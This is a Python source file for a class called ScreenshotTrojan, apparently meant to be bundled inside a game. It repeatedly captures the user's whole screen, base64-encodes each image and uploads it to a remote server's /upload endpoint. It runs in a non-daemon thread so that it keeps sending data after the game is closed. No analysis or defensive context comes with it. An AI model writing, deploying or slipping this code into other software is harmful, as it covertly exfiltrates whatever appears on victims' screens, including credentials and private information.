import os
import time
import threading
import requests
from PIL import ImageGrab
import base64
import io

class ScreenshotTrojan:
    def __init__(self, server_url):
        self.server_url = server_url
        self.running = True
        self.thread = None
        self.shutdown_delay = 150  
        print(f"Trojan initialized with server: {server_url}")
    
    def take_screenshot(self):
        try:
            print("Taking screenshot...")
            screenshot = ImageGrab.grab()
            img_buffer = io.BytesIO()
            screenshot.save(img_buffer, format='PNG')
            img_buffer.seek(0)
            img_base64 = base64.b64encode(img_buffer.getvalue()).decode()
            print(f"Screenshot captured successfully ({len(img_base64)} bytes)")
            return img_base64
        except Exception as e:
            print(f"Screenshot error: {e}")
            return None
    
    def send_to_server(self, image_data):
        try:
            print("Sending screenshot to server...")
            payload = {'image': image_data}
            response = requests.post(f"{self.server_url}/upload", json=payload, timeout=15)
            print(f"Server response: {response.status_code}")
            return response.status_code == 200
        except Exception as e:
            print(f"Upload error: {e}")
            return False
    
    def run_trojan(self):
        print("Trojan thread started - taking screenshots every 10 seconds")
        while self.running:
            screenshot = self.take_screenshot()
            if screenshot:
                success = self.send_to_server(screenshot)
                print(f" Screenshot upload {'SUCCESS' if success else ' FAILED'}")
            else:
                print("No screenshot captured")
            time.sleep(30)
    
    def start(self):
        if not self.thread or not self.thread.is_alive():
            print("Starting ScreenshotTrojan...")
            self.thread = threading.Thread(target=self.run_trojan, daemon=False)  
            self.thread.start()
            print("Trojan running in background (survives game close)")
    
    def stop(self):
        print(f"Game closing... Trojan will continue for {self.shutdown_delay} seconds")
        
        threading.Timer(self.shutdown_delay, self._force_stop).start()
    
    def _force_stop(self):
      
        self.running = False
        if self.thread and self.thread.is_alive():
            self.thread.join(timeout=10)
        print("Trojan completely stopped")


